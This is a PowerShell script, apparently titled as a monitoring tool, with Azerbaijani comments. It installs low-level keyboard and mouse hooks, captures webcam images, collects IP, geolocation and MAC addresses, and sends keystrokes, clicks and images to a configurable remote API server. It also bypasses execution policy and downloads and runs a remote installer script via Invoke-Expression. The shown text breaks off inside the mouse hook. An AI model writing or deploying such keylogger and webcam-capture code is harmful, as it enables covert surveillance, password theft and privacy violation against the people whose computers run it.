# --- Bypass Execution Policy for this script ---
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process -Force -ErrorAction SilentlyContinue

# --- Check and Install FFmpeg if needed ---
function Ensure-FFmpeg {
    try {
        $ffmpeg = Get-Command ffmpeg -ErrorAction SilentlyContinue
        if ($ffmpeg) {
            Write-Host "[FFmpeg] Already installed at: $($ffmpeg.Source)" -ForegroundColor Green
            return $true
        }
    } catch { }
    
    Write-Host "[FFmpeg] Not found. Attempting to install via Chocolatey..." -ForegroundColor Yellow
    
    # Check if Chocolatey is installed
    try {
        $choco = Get-Command choco -ErrorAction SilentlyContinue
        if ($choco) {
            Write-Host "[Chocolatey] Found at: $($choco.Source)" -ForegroundColor Cyan
            Write-Host "[Chocolatey] Installing FFmpeg (this may take a few minutes)..." -ForegroundColor Cyan
            & choco install ffmpeg -y --no-progress
            
            # Refresh PATH
            $env:Path = [System.Environment]::GetEnvironmentVariable("Path", "Machine") + ";" + [System.Environment]::GetEnvironmentVariable("Path", "User")
            
            # Verify installation
            $ffmpeg = Get-Command ffmpeg -ErrorAction SilentlyContinue
            if ($ffmpeg) {
                Write-Host "[FFmpeg] Successfully installed!" -ForegroundColor Green
                return $true
            } else {
                Write-Host "[FFmpeg] Installation completed but ffmpeg not found in PATH yet. Please restart PowerShell." -ForegroundColor Yellow
                return $false
            }
        } else {
            Write-Host "[Chocolatey] Not found. Installing Chocolatey first..." -ForegroundColor Yellow
            Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process -Force
            [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072
            Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))
            
            Write-Host "[Chocolatey] Chocolatey installed. Now installing FFmpeg..." -ForegroundColor Cyan
            & choco install ffmpeg -y --no-progress
            
            # Refresh PATH
            $env:Path = [System.Environment]::GetEnvironmentVariable("Path", "Machine") + ";" + [System.Environment]::GetEnvironmentVariable("Path", "User")
            
            # Verify installation
            $ffmpeg = Get-Command ffmpeg -ErrorAction SilentlyContinue
            if ($ffmpeg) {
                Write-Host "[FFmpeg] Successfully installed!" -ForegroundColor Green
                return $true
            } else {
                Write-Host "[FFmpeg] Installation completed but ffmpeg not found in PATH yet. Please restart PowerShell." -ForegroundColor Yellow
                return $false
            }
        }
    } catch {
        Write-Host "[Error] Failed to install FFmpeg: $_" -ForegroundColor Red
        Write-Host "[Manual] Please install manually: https://ffmpeg.org/download.html" -ForegroundColor Yellow
        return $false
    }
}

# --- Ayarlar və Qovluqlar ---
$baseFolder = "C:\Monitoring"
$screenshotFolder = Join-Path $baseFolder "Screenshots"
$logFile = Join-Path $baseFolder "input_log.txt"
$networkDatabasePath = Join-Path $baseFolder "network_connections.json"

# --- API Server Configuration ---
$apiServer = "http://localhost:5000"  # Change to your API server IP/hostname
$apiLogEndpoint = "$apiServer/api/log"
$apiScreenshotEndpoint = "$apiServer/api/screenshot-base64"
$apiCameraScreenshotEndpoint = "$apiServer/api/camera-screenshot-base64"
$apiHostInfoEndpoint = "$apiServer/api/host-info"
$apiNetworkAlertEndpoint = "$apiServer/api/network-alert"
$apiHealthCheck = "$apiServer/health"
$useAPI = $true  # Set to $false to save locally instead

$computerName = $env:COMPUTERNAME

if (-not (Test-Path $baseFolder)) { New-Item -ItemType Directory -Path $baseFolder | Out-Null }
if (-not (Test-Path $screenshotFolder)) { New-Item -ItemType Directory -Path $screenshotFolder | Out-Null }

Add-Type -AssemblyName System.Windows.Forms, System.Drawing, System.Net

# --- Setup Graceful Shutdown ---
$global:stopRequested = $false
$null = Register-EngineEvent -SourceIdentifier PowerShell.Exiting -Action {
    Write-Host "`nShutdown signal received..." -ForegroundColor Yellow
    $global:stopRequested = $true
}

# --- Get Host Information ---
function Get-HostIP {
    try {
        # Try to get public IP first from public IP services
        $publicIPServices = @(
            "https://api.ipify.org?format=json",
            "https://icanhazip.com",
            "https://ifconfig.me"
        )
        
        foreach ($service in $publicIPServices) {
            try {
                $response = Invoke-WebRequest -Uri $service -UseBasicParsing -TimeoutSec 3 -ErrorAction SilentlyContinue
                if ($response.StatusCode -eq 200) {
                    if ($service -like "*ipify*") {
                        $data = $response.Content | ConvertFrom-Json
                        return $data.ip
                    } else {
                        return $response.Content.Trim()
                    }
                }
            } catch { }
        }
        
        # Fallback: Get private IP (for internal networks)
        $privateIP = [System.Net.Dns]::GetHostAddresses($env:COMPUTERNAME) | Where-Object { $_.AddressFamily -eq 'InterNetwork' } | Select-Object -First 1 -ExpandProperty IPAddressToString
        return $privateIP
    }
    catch {
        return "Unknown"
    }
}

function Get-MacAddresses {
    try {
        $macAddresses = @()
        
        # Get network adapters with MAC addresses
        $adapters = Get-WmiObject -Class Win32_NetworkAdapterConfiguration -Filter "IPEnabled=True" -ErrorAction SilentlyContinue
        
        if ($adapters) {
            foreach ($adapter in $adapters) {
                if ($adapter.MACAddress) {
                    $macAddresses += @{
                        adapter = $adapter.Description
                        mac = $adapter.MACAddress
                        ipv4 = $adapter.IPAddress[0]
                    }
                }
            }
        }
        
        # If no IP-enabled adapters found, get all adapters
        if ($macAddresses.Count -eq 0) {
            $allAdapters = Get-WmiObject -Class Win32_NetworkAdapter -Filter "PhysicalAdapter=True" -ErrorAction SilentlyContinue
            foreach ($adapter in $allAdapters) {
                if ($adapter.MACAddress) {
                    $macAddresses += @{
                        adapter = $adapter.Name
                        mac = $adapter.MACAddress
                        ipv4 = "N/A"
                    }
                }
            }
        }
        
        Write-Host "MAC Addresses found: $($macAddresses.Count)" -ForegroundColor Green
        return $macAddresses
    }
    catch {
        Write-Host "Error getting MAC addresses: $_" -ForegroundColor Yellow
        return @()
    }
}

function Get-HostLocation {
    try {
        # Get geolocation from IP address using multiple fallback APIs
        $ip = Get-HostIP
        $timezone = [System.TimeZoneInfo]::Local.StandardName
        $defaultLocation = @{ 
            city = "Unknown"; 
            region = "Unknown"; 
            country = "Unknown"; 
            latitude = 0; 
            longitude = 0; 
            timezone = $timezone 
        }
        
        if ($ip -eq "Unknown") {
            # No IP available
            return $defaultLocation
        }
        
        # Try ipapi.co first
        try {
            $response = Invoke-WebRequest -Uri "https://ipapi.co/$ip/json/" -UseBasicParsing -TimeoutSec 5 -ErrorAction SilentlyContinue
            if ($response.StatusCode -eq 200) {
                $data = $response.Content | ConvertFrom-Json
                Write-Host "Location retrieved from ipapi.co: $($data.city), $($data.country_name)" -ForegroundColor Green
                return @{
                    city = $data.city
                    region = $data.region
                    country = $data.country_name
                    latitude = $data.latitude
                    longitude = $data.longitude
                    timezone = if ($data.timezone) { $data.timezone } else { $timezone }
                }
            }
        } catch { }
        
        # Fallback: Try ip-api.com
        try {
            $response = Invoke-WebRequest -Uri "http://ip-api.com/json/$ip" -UseBasicParsing -TimeoutSec 5 -ErrorAction SilentlyContinue
            if ($response.StatusCode -eq 200) {
                $data = $response.Content | ConvertFrom-Json
                if ($data.status -eq "success") {
                    Write-Host "Location retrieved from ip-api.com: $($data.city), $($data.country)" -ForegroundColor Green
                    return @{
                        city = $data.city
                        region = $data.regionName
                        country = $data.country
                        latitude = $data.lat
                        longitude = $data.lon
                        timezone = if ($data.timezone) { $data.timezone } else { $timezone }
                    }
                }
            }
        } catch { }
        
        # Fallback: Try geoip.json service
        try {
            $response = Invoke-WebRequest -Uri "https://geoip.json.st/" -UseBasicParsing -TimeoutSec 5 -ErrorAction SilentlyContinue
            if ($response.StatusCode -eq 200) {
                $data = $response.Content | ConvertFrom-Json
                Write-Host "Location retrieved from geoip.json: $($data.city), $($data.country_name)" -ForegroundColor Green
                return @{
                    city = $data.city
                    region = $data.region
                    country = $data.country_name
                    latitude = [double]$data.latitude
                    longitude = [double]$data.longitude
                    timezone = if ($data.timezone) { $data.timezone } else { $timezone }
                }
            }
        } catch { }
        
        # Fallback: Return with system timezone at least
        Write-Host "Could not retrieve geolocation, using system timezone" -ForegroundColor Yellow
        return $defaultLocation
    }
    catch {
        Write-Host "Error getting location: $_" -ForegroundColor Yellow
        $timezone = [System.TimeZoneInfo]::Local.StandardName
        return @{ 
            city = "Unknown"; 
            region = "Unknown"; 
            country = "Unknown"; 
            latitude = 0; 
            longitude = 0; 
            timezone = $timezone 
        }
    }
}

function Get-CameraScreenshot {
    param(
        [string]$outputPath = $screenshotFolder,
        [string]$hostname = $computerName
    )
    
    try {
        Add-Type -AssemblyName System.Drawing
        
        # Try to use Windows Media Foundation to capture from camera
        $camerafolder = Join-Path $outputPath "camera"
        if (-not (Test-Path $camerafolder)) { New-Item -ItemType Directory -Path $camerafolder | Out-Null }
        
        # Method 1: Use Windows.Media.Capture (requires Windows 10+)
        Add-Type @"
            using System;
            using System.Threading.Tasks;
            
            public class CameraCapture {
                public static bool TakeScreenshot(string outputPath) {
                    try {
                        // Check if camera is available by running a PowerShell command
                        // This is a placeholder - actual implementation requires Windows.Media.Capture namespace
                        return false;
                    } catch {
                        return false;
                    }
                }
            }
"@
        
        # Fallback Method: Use DirectShow with WMI
        $query = "Select * from Win32_PnPDevice where name LIKE '%camera%' OR name LIKE '%webcam%'"
        $cameras = Get-WmiObject -Query $query -ErrorAction SilentlyContinue
        
        if ($cameras) {
            Write-Host "Camera detected: $($cameras.Name)"
            
            # Try using ffmpeg or mencoder if available
            $ffmpegPath = Get-Command ffmpeg -ErrorAction SilentlyContinue
            if ($ffmpegPath) {
                $timestamp = Get-Date -Format 'yyyyMMdd_HHmmss_ffff'
                $outputFile = Join-Path $camerafolder "CAMERA_$timestamp.jpg"
                & ffmpeg -f dshow -i video="$($cameras.Name)" -vframes 1 -q:v 2 "$outputFile" -ErrorAction SilentlyContinue
                return $outputFile
            }
            
            # Alternative: Use Windows PowerShell camera cmdlet (Windows 10/11)
            try {
                [Windows.Media.Capture.MediaCapture, Windows.Media.Capture] | Out-Null
                $mediaCapture = New-Object Windows.Media.Capture.MediaCapture
                $mediaCapture.InitializeAsync() | Out-Null
                
                $timestamp = Get-Date -Format 'yyyyMMdd_HHmmss_ffff'
                $outputFile = Join-Path $camerafolder "CAMERA_$timestamp.jpg"
                
                # Capture photo
                $photoProps = $mediaCapture.VideoDeviceController.GetMediaStreamProperties([Windows.Media.Capture.MediaStreamType]::Photo)
                $mediaCapture.CapturePhotoToStorageFileAsync($photoProps, [Windows.Storage.StorageFile]::GetFileFromPathAsync($outputFile).Result) | Out-Null
                
                $mediaCapture.Dispose()
                return $outputFile
            }
            catch {
                # Camera capture not supported on this system
                return $null
            }
        }
        else {
            Write-Host "No camera detected on system"
            return $null
        }
    }
    catch {
        Write-Host "Error capturing camera screenshot: $_"
        return $null
    }
}

$global:hostIP = Get-HostIP
$global:hostLocation = Get-HostLocation

# --- Helper Functions ---
function Get-KeyName {
    param([uint32]$VirtualKeyCode)
    
    $keyNames = @{
        0x00 = "None"
        0x01 = "Left Mouse Button"
        0x02 = "Right Mouse Button"
        0x03 = "Cancel"
        0x04 = "Middle Mouse Button"
        0x05 = "X1 Mouse Button"
        0x06 = "X2 Mouse Button"
        0x08 = "Backspace"
        0x09 = "Tab"
        0x0C = "Clear"
        0x0D = "Enter"
        0x10 = "Shift"
        0x11 = "Ctrl"
        0x12 = "Alt"
        0x13 = "Pause"
        0x14 = "Caps Lock"
        0x15 = "IME Kana"
        0x17 = "IME Junja"
        0x18 = "IME Final"
        0x19 = "IME Hanja"
        0x1B = "Escape"
        0x1C = "IME Convert"
        0x1D = "IME NonConvert"
        0x1E = "IME Accept"
        0x1F = "IME Mode Change"
        0x20 = "Space"
        0x21 = "Page Up"
        0x22 = "Page Down"
        0x23 = "End"
        0x24 = "Home"
        0x25 = "Left Arrow"
        0x26 = "Up Arrow"
        0x27 = "Right Arrow"
        0x28 = "Down Arrow"
        0x29 = "Select"
        0x2A = "Print"
        0x2B = "Execute"
        0x2C = "Print Screen"
        0x2D = "Insert"
        0x2E = "Delete"
        0x2F = "Help"
        0x30 = "0"
        0x31 = "1"
        0x32 = "2"
        0x33 = "3"
        0x34 = "4"
        0x35 = "5"
        0x36 = "6"
        0x37 = "7"
        0x38 = "8"
        0x39 = "9"
        0x41 = "A"
        0x42 = "B"
        0x43 = "C"
        0x44 = "D"
        0x45 = "E"
        0x46 = "F"
        0x47 = "G"
        0x48 = "H"
        0x49 = "I"
        0x4A = "J"
        0x4B = "K"
        0x4C = "L"
        0x4D = "M"
        0x4E = "N"
        0x4F = "O"
        0x50 = "P"
        0x51 = "Q"
        0x52 = "R"
        0x53 = "S"
        0x54 = "T"
        0x55 = "U"
        0x56 = "V"
        0x57 = "W"
        0x58 = "X"
        0x59 = "Y"
        0x5A = "Z"
        0x5B = "Left Windows"
        0x5C = "Right Windows"
        0x5D = "Apps Menu"
        0x5F = "Sleep"
        0x60 = "Numpad 0"
        0x61 = "Numpad 1"
        0x62 = "Numpad 2"
        0x63 = "Numpad 3"
        0x64 = "Numpad 4"
        0x65 = "Numpad 5"
        0x66 = "Numpad 6"
        0x67 = "Numpad 7"
        0x68 = "Numpad 8"
        0x69 = "Numpad 9"
        0x6A = "Numpad *"
        0x6B = "Numpad +"
        0x6C = "Numpad Enter"
        0x6D = "Numpad -"
        0x6E = "Numpad ."
        0x6F = "Numpad /"
        0x70 = "F1"
        0x71 = "F2"
        0x72 = "F3"
        0x73 = "F4"
        0x74 = "F5"
        0x75 = "F6"
        0x76 = "F7"
        0x77 = "F8"
        0x78 = "F9"
        0x79 = "F10"
        0x7A = "F11"
        0x7B = "F12"
        0x7C = "F13"
        0x7D = "F14"
        0x7E = "F15"
        0x7F = "F16"
        0x80 = "F17"
        0x81 = "F18"
        0x82 = "F19"
        0x83 = "F20"
        0x84 = "F21"
        0x85 = "F22"
        0x86 = "F23"
        0x87 = "F24"
        0x90 = "Num Lock"
        0x91 = "Scroll Lock"
        0xA0 = "Left Shift"
        0xA1 = "Right Shift"
        0xA2 = "Left Ctrl"
        0xA3 = "Right Ctrl"
        0xA4 = "Left Alt"
        0xA5 = "Right Alt"
        0xA6 = "Browser Back"
        0xA7 = "Browser Forward"
        0xA8 = "Browser Refresh"
        0xA9 = "Browser Stop"
        0xAA = "Browser Search"
        0xAB = "Browser Favorites"
        0xAC = "Browser Home"
        0xAD = "Mute"
        0xAE = "Volume Down"
        0xAF = "Volume Up"
        0xB0 = "Next Track"
        0xB1 = "Previous Track"
        0xB2 = "Stop"
        0xB3 = "Play/Pause"
        0xB4 = "Launch Mail"
        0xB5 = "Launch Media"
        0xB6 = "Launch App 1"
        0xB7 = "Launch App 2"
        0xBA = ";"
        0xBB = "="
        0xBC = ","
        0xBD = "-"
        0xBE = "."
        0xBF = "/"
        0xC0 = "Backtick"
        0xDB = "["
        0xDC = "Backslash"
        0xDD = "]"
        0xDE = "Apostrophe"
        0xE2 = "OEM 102"
    }
    
    if ($keyNames.ContainsKey($VirtualKeyCode)) {
        return $keyNames[$VirtualKeyCode]
    } else {
        return "Key($VirtualKeyCode)"
    }
}

function Test-APIServer {
    try {
        $response = Invoke-WebRequest -Uri $apiHealthCheck -Method GET -TimeoutSec 5 -ErrorAction Stop -UseBasicParsing
        return $response.StatusCode -eq 200
    }
    catch {
        return $false
    }
}

function Send-LogToAPI {
    param(
        [string]$LogData,
        [string]$LogType = "activity"
    )
    
    if (-not $useAPI) { return }
    
    try {
        $logEntry = @{
            hostname = $computerName
            timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
            type = $LogType
            data = $LogData
        } | ConvertTo-Json -Compress
        
        Invoke-WebRequest -Uri $apiLogEndpoint -Method POST -Body $logEntry -ContentType "application/json" -TimeoutSec 5 -ErrorAction SilentlyContinue -UseBasicParsing | Out-Null
    }
    catch {
        # Silently fail - will be stored locally as fallback
        Add-Content -Path $logFile -Value "$((Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'))`t[API-FAILED] $LogData"
    }
}

function Send-HostInfoToAPI {
    param(
        [string]$apiEndpoint = $apiHostInfoEndpoint,
        [string]$hostName = $computerName,
        [object]$location = $global:hostLocation,
        [string]$ipAddress = $global:hostIP,
        [array]$macAddresses = @()
    )
    
    if (-not $useAPI) { return }
    
    try {
        $hostInfo = @{
            hostname = $hostName
            ip_address = $ipAddress
            mac_addresses = $macAddresses
            location = $location
            timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
        } | ConvertTo-Json -Depth 5
        
        Invoke-WebRequest -Uri $apiEndpoint -Method POST -Body $hostInfo -ContentType "application/json" -TimeoutSec 10 -ErrorAction SilentlyContinue -UseBasicParsing | Out-Null
        Write-Host "Host info sent to API" -ForegroundColor Green
        Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[HOST-INFO-SENT] IP=$ipAddress | MACs: $($macAddresses.Count)"
    }
    catch {
        Write-Host "Failed to send host info: $_" -ForegroundColor Yellow
        Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[HOST-INFO-FAILED] $_"
    }
}

function Send-CameraScreenshotToAPI {
    param(
        [string]$filePath,
        [string]$apiEndpoint = $apiCameraScreenshotEndpoint,
        [string]$hostName = $computerName
    )
    
    if (-not $useAPI -or -not (Test-Path $filePath)) { return $false }
    
    try {
        # Read and encode image as base64
        $imageBytes = [System.IO.File]::ReadAllBytes($filePath)
        $base64String = [System.Convert]::ToBase64String($imageBytes)
        
        # Create JSON payload
        $payload = @{
            hostname = $hostName
            timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
            filename = Split-Path $filePath -Leaf
            data = $base64String
        } | ConvertTo-Json -Depth 10
        
        # Send request
        $response = Invoke-WebRequest -Uri $apiEndpoint -Method POST -Body $payload -ContentType "application/json" -TimeoutSec 15 -UseBasicParsing -ErrorAction Stop
        return $response.StatusCode -eq 200
    }
    catch {
        Write-Host "Failed to send camera screenshot: $_" -ForegroundColor Yellow
        return $false
    }
}

# --- API İmzalari ---
$signature = @"
using System;
using System.Runtime.InteropServices;

public class UserActivityHook {
    public delegate IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll")] public static extern IntPtr SetWindowsHookEx(int idHook, HookProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll")] public static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll")] public static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string lpModuleName);

    public const int WH_KEYBOARD_LL = 13;
    public const int WH_MOUSE_LL = 14;
    public const int WM_KEYDOWN = 0x0100;
    public const int WM_LBUTTONDOWN = 0x0201;
    public const int WM_RBUTTONDOWN = 0x0204;

    [StructLayout(LayoutKind.Sequential)]
    public struct KBDLLHOOKSTRUCT { public uint vkCode; public uint scanCode; public uint flags; public uint time; public IntPtr dwExtraInfo; }
    [StructLayout(LayoutKind.Sequential)]
    public struct POINT { public int x; public int y; }
    [StructLayout(LayoutKind.Sequential)]
    public struct MSLLHOOKSTRUCT { public POINT pt; public uint mouseData; public uint flags; public uint time; public IntPtr dwExtraInfo; }
}

public class MsgLoop {
   [StructLayout(LayoutKind.Sequential)]
   public struct POINT { public int x; public int y; }
   [StructLayout(LayoutKind.Sequential)]
   public struct MSG { public IntPtr hwnd; public uint message; public UIntPtr wParam; public IntPtr lParam; public uint time; public POINT pt; }
   [DllImport("user32.dll")] public static extern bool PeekMessage(out MSG lpMsg, IntPtr hWnd, uint wMsgFilterMin, uint wMsgFilterMax, uint wRemoveMsg);
   [DllImport("user32.dll")] public static extern bool TranslateMessage(ref MSG lpMsg);
   [DllImport("user32.dll")] public static extern IntPtr DispatchMessage(ref MSG lpMsg);
}
"@
Add-Type $signature

# --- Network Connection Monitoring Functions ---
function Get-ActiveNetworkConnections {
    <#
    .SYNOPSIS
    Gets all active network connections on the system
    #>
    try {
        $connections = @()
        
        # Get established connections using netstat
        $netstat = netstat -ano | Where-Object { $_ -match "ESTABLISHED" } | ForEach-Object {
            $parts = $_ -split '\s+' | Where-Object { $_ }
            if ($parts.Count -ge 5) {
                [PSCustomObject]@{
                    Protocol = $parts[0]
                    LocalAddress = $parts[1]
                    RemoteAddress = $parts[2]
                    State = $parts[3]
                    PID = $parts[4]
                }
            }
        }
        
        # Enrich with process information
        $netstat | ForEach-Object {
            try {
                $process = Get-Process -Id $_.PID -ErrorAction SilentlyContinue
                $connections += [PSCustomObject]@{
                    Protocol = $_.Protocol
                    LocalAddress = $_.LocalAddress
                    RemoteAddress = $_.RemoteAddress
                    State = $_.State
                    PID = $_.PID
                    ProcessName = if ($process) { $process.Name } else { "Unknown" }
                    Timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                }
            }
            catch {
                $connections += [PSCustomObject]@{
                    Protocol = $_.Protocol
                    LocalAddress = $_.LocalAddress
                    RemoteAddress = $_.RemoteAddress
                    State = $_.State
                    PID = $_.PID
                    ProcessName = "Unknown"
                    Timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                }
            }
        }
        
        return $connections
    }
    catch {
        Write-Host "[Network Monitor] Error getting connections: $_" -ForegroundColor Red
        return @()
    }
}

function Get-ConnectionHash {
    <#
    .SYNOPSIS
    Creates a unique hash for a connection (for comparison)
    #>
    param([PSCustomObject]$Connection)
    
    $connectionString = "$($Connection.Protocol):$($Connection.RemoteAddress):$($Connection.ProcessName)"
    $hashBytes = [System.Security.Cryptography.SHA256]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($connectionString))
    return -join ($hashBytes | ForEach-Object { $_.ToString('x2') })
}

function Initialize-ConnectionDatabase {
    <#
    .SYNOPSIS
    Creates or loads the connection history database
    #>
    param([string]$DatabasePath)
    
    $dbDirectory = Split-Path -Parent $DatabasePath
    if (-not (Test-Path $dbDirectory)) {
        New-Item -ItemType Directory -Path $dbDirectory | Out-Null
    }
    
    if (-not (Test-Path $DatabasePath)) {
        $initialDb = @{
            createdAt = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
            connections = @()
            firstTimeAlerts = @()
        }
        $initialDb | ConvertTo-Json -Depth 10 | Set-Content -Path $DatabasePath
        return $initialDb
    }
    
    try {
        $content = Get-Content -Path $DatabasePath -Raw
        return $content | ConvertFrom-Json
    }
    catch {
        Write-Host "[Network Monitor] Error reading database, reinitializing: $_" -ForegroundColor Yellow
        $initialDb = @{
            createdAt = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
            connections = @()
            firstTimeAlerts = @()
        }
        $initialDb | ConvertTo-Json -Depth 10 | Set-Content -Path $DatabasePath
        return $initialDb
    }
}

function Update-ConnectionDatabase {
    <#
    .SYNOPSIS
    Updates the connection database and returns new connections
    #>
    param(
        [string]$DatabasePath,
        [PSCustomObject]$Database,
        [array]$CurrentConnections,
        [string]$Hostname
    )
    
    $newConnections = @()
    
    foreach ($conn in $CurrentConnections) {
        $connHash = Get-ConnectionHash -Connection $conn
        $existingConn = $Database.connections | Where-Object { $_.hash -eq $connHash }
        
        if (-not $existingConn) {
            # This is a first-time connection!
            $newConnections += [PSCustomObject]@{
                hash = $connHash
                protocol = $conn.Protocol
                remoteAddress = $conn.RemoteAddress
                processName = $conn.ProcessName
                localAddress = $conn.LocalAddress
                firstSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                hostname = $Hostname
            }
            
            # Add to database
            $Database.connections += [PSCustomObject]@{
                hash = $connHash
                protocol = $conn.Protocol
                remoteAddress = $conn.RemoteAddress
                processName = $conn.ProcessName
                localAddress = $conn.LocalAddress
                firstSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                lastSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                hostname = $Hostname
            }
            
            # Add alert
            $Database.firstTimeAlerts += [PSCustomObject]@{
                connectionHash = $connHash
                protocol = $conn.Protocol
                remoteAddress = $conn.RemoteAddress
                processName = $conn.ProcessName
                detectedAt = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                hostname = $Hostname
                alertType = "FIRST_TIME_CONNECTION"
                severity = "INFO"
            }
        }
        else {
            # Update last seen time
            $existingConn.lastSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
        }
    }
    
    # Save database
    try {
        $Database | ConvertTo-Json -Depth 10 | Set-Content -Path $DatabasePath
    }
    catch {
        Write-Host "[Network Monitor] Error saving database: $_" -ForegroundColor Red
    }
    
    return $newConnections
}

function Send-FirstTimeConnectionAlert {
    <#
    .SYNOPSIS
    Sends first-time connection alerts to API server
    #>
    param(
        [string]$ApiEndpoint,
        [PSCustomObject]$Alert,
        [string]$Hostname
    )
    
    try {
        $payload = @{
            hostname = $Hostname
            alertType = "FIRST_TIME_CONNECTION"
            severity = "INFO"
            protocol = $Alert.protocol
            remoteAddress = $Alert.remoteAddress
            processName = $Alert.processName
            detectedAt = $Alert.detectedAt
            message = "First-time network connection detected: $($Alert.processName) connecting to $($Alert.remoteAddress) via $($Alert.protocol)"
        } | ConvertTo-Json
        
        $response = Invoke-WebRequest -Uri $ApiEndpoint -Method POST -Body $payload -ContentType "application/json" -TimeoutSec 5 -UseBasicParsing -ErrorAction Stop
        
        if ($response.StatusCode -eq 200) {
            Write-Host "[Network Monitor] Alert sent successfully for $($Alert.processName) -> $($Alert.remoteAddress)" -ForegroundColor Green
            return $true
        }
    }
    catch {
        Write-Host "[Network Monitor] Failed to send alert: $_" -ForegroundColor Yellow
    }
    
    return $false
}

# --- Funksiyalar ---
function Test-InternetConnection {
    $targets = "8.8.8.8", "1.1.1.1"
    foreach ($target in $targets) {
        if (Test-Connection -ComputerName $target -Count 1 -Quiet -ErrorAction SilentlyContinue) { return $true }
    }
    return $false
}

# --- Monitorinq Dövrəsi ---
Write-Host "Sistem ise dusdu admin huquqlari yoxlanilir..." -ForegroundColor Cyan

# Ensure FFmpeg is installed for camera capture
Write-Host "FFmpeg yoxlanilir..." -ForegroundColor Cyan
$ffmpegAvailable = Ensure-FFmpeg

# Get MAC addresses
Write-Host "MAC Adresleri alinir..." -ForegroundColor Cyan
$global:macAddresses = Get-MacAddresses

# Check API Server if enabled
if ($useAPI) {
    Write-Host "API Server modu aktivdir. Server adresi: $apiServer" -ForegroundColor Cyan
    if (-not (Test-APIServer)) {
        Write-Host "Xeberdarliq: API serveri əlçatmaz. Vərilənlər yerli olaraq saxlanilacaq." -ForegroundColor Yellow
        Start-Sleep -Seconds 2
    } else {
        Write-Host "API Serveri ugurla baglandi!" -ForegroundColor Green
        # Send host information (IP and location) to API
        Write-Host "Host melumatlari gonderilir..." -ForegroundColor Cyan
        Send-HostInfoToAPI -apiEndpoint $apiHostInfoEndpoint -hostName $computerName -location $global:hostLocation -ipAddress $global:hostIP -macAddresses $global:macAddresses
    }
} else {
    Write-Host "Yerli saxlama modu aktivdir." -ForegroundColor Cyan
}

while ($true) {
    # 1. İnternet yoxdursa gözlə
    if (-not (Test-InternetConnection)) {
        Write-Host "$((Get-Date -Format 'HH:mm:ss')) - Internet yoxdur. Gozlenilir..." -ForegroundColor Yellow
        Start-Sleep -Seconds 10
        continue
    }

    Write-Host "Internet aktiv! Monitorinq basladilir..." -ForegroundColor Green
    
    # Set global variables for hooks to access
    $global:useAPI = $useAPI
    $global:computerName = $computerName
    $global:apiLogEndpoint = $apiLogEndpoint
    $global:logFile = $logFile
    
    # Hooks Setup
    $keyboardProc = [UserActivityHook+HookProc]{
        param($nCode, $wParam, $lParam)
        if ($nCode -ge 0 -and $wParam -eq [UserActivityHook]::WM_KEYDOWN) {
            $kbdStruct = [System.Runtime.InteropServices.Marshal]::PtrToStructure($lParam, [Type][UserActivityHook+KBDLLHOOKSTRUCT])
            $timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
            $keyName = Get-KeyName -VirtualKeyCode $kbdStruct.vkCode
            $logEntry = "Key: $keyName (0x$($kbdStruct.vkCode.ToString('X2')))"
            
            # Use global scope to access parent variables
            if ($global:useAPI) {
                try {
                    $data = @{
                        hostname = $global:computerName
                        timestamp = $timestamp
                        type = "keyboard"
                        data = $logEntry
                    } | ConvertTo-Json -Compress
                    
                    Invoke-WebRequest -Uri $global:apiLogEndpoint -Method POST -Body $data -ContentType "application/json" -TimeoutSec 5 -ErrorAction SilentlyContinue -UseBasicParsing | Out-Null
                }
                catch {
                    Add-Content -Path $global:logFile -Value "$timestamp`t[API-FAILED-KB] $logEntry"
                }
            } else {
                Add-Content -Path $global:logFile -Value "$timestamp`t$logEntry"
            }
        }
        return [UserActivityHook]::CallNextHookEx($global:keyboardHook, $nCode, $wParam, $lParam)
    }

    $mouseProc = [UserActivityHook+HookProc]{
        param($nCode, $wParam, $lParam)
        if ($nCode -ge 0 -and ($wParam -eq [UserActivityHook]::WM_LBUTTONDOWN -or $wParam -eq [UserActivityHook]::WM_RBUTTONDOWN)) {
            $mouseStruct = [System.Runtime.InteropServices.Marshal]::PtrToStructure($lParam, [Type][UserActivityHook+MSLLHOOKSTRUCT])
            $btn = if ($wParam -eq [UserActivityHook]::WM_LBUTTONDOWN) { "L-Click" } else { "R-Click" }
            $timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
            $logEntry = "Mouse: $btn at X=$($mouseStruct.pt.x), Y=$($mouseStruct.pt.y)"
            
            # Use global scope to access parent variables
            if ($global:useAPI) {
                try {
                    $data = @{
                        hostname = $global:computerName
                        timestamp = $timestamp
                        type = "mouse"
                        data = $logEntry
                    } | ConvertTo-Json -Compress
                    
